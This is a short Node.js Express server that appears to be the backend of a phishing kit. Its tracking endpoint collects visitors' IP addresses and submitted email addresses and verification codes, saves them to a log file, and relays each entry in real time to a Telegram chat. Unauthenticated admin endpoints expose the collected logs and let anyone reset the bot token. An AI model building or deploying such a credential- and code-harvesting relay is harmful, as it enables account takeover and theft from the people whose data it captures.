
const express = require('express');
const cors = require('cors');
const bodyParser = require('body-parser');
const TelegramBot = require('node-telegram-bot-api'); // Make sure this is installed
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = 5000;

app.use(cors());
app.use(bodyParser.json());

const CONFIG_FILE = path.join(__dirname, 'config.json');
const LOGS_FILE = path.join(__dirname, 'user_logs.json');

let config = { botToken: '', chatId: '' };
let logs = [];

// Check if files exist before loading
if (fs.existsSync(CONFIG_FILE)) config = JSON.parse(fs.readFileSync(CONFIG_FILE));
if (fs.existsSync(LOGS_FILE)) logs = JSON.parse(fs.readFileSync(LOGS_FILE));

// 2. Fix: Don't initialize bot until we have a token
let bot = null; 
if (config.botToken) {
    bot = new TelegramBot(config.botToken, { polling: false }); // polling: false for manual use
    console.log("Bot Loaded Successfully");
}

const saveConfig = () => fs.writeFileSync(CONFIG_FILE, JSON.stringify(config));
const saveLogs = () => fs.writeFileSync(LOGS_FILE, JSON.stringify(logs));

const generateUserId = (ip) => `USER-${ip.split('.').join('-')}`;

// Send Telegram Message
const sendTG = (message) => {
    if (bot && config.chatId) {
        bot.sendMessage(config.chatId, message).catch(console.error);
    }
};

// 3. Fix: Use (req, res) for Express
app.post('/api/admin/config', (req, res) => {
    const { botToken, chatId } = req.body;
    config.botToken = botToken;
    config.chatId = chatId;
    saveConfig();
    
    // Reload bot with new token
    bot = new TelegramBot(botToken, { polling: false });
    sendTG(`✅ Settings Updated. Listening...`);
    res.json({ success: true }); // Changed res.send to res.json
});

app.get('/api/admin/logs', (req, res) => {
    res.json(logs); // Changed res.send to res.json
});

app.post('/api/track', (req, res) => {
    const { type, data } = req.body;
    
    const clientIp = req.ip || req.headers['x-forwarded-for'] || 'Unknown';
    const userId = generateUserId(clientIp);

    const logEntry = {
        userId,
        ip: clientIp,
        timestamp: new Date().toISOString(),
        type,
        details: data
    };

    logs.push(logEntry);
    saveLogs();

    let message = `🚨 **NEW EVENT: ${type.toUpperCase()}**\n`;
    message += `User ID: *${userId}*\n`;
    message += `IP: ${clientIp}\n`;
    
    if (data.email) message += `Email: ${data.email}\n`;
    if (data.code) message += `Code: *${data.code}*\n`;

    try {
        if(bot && config.chatId) {
             bot.sendMessage(config.chatId, message, { parse_mode: 'Markdown' });
        }
        res.json({ success: true, userId });
    } catch (error) {
        console.error('Telegram Error:', error);
        res.json({ success: false, error: 'Error' });
    }
});

app.listen(PORT, () => {
    console.log(`Server running on http://localhost:${PORT}`);
});
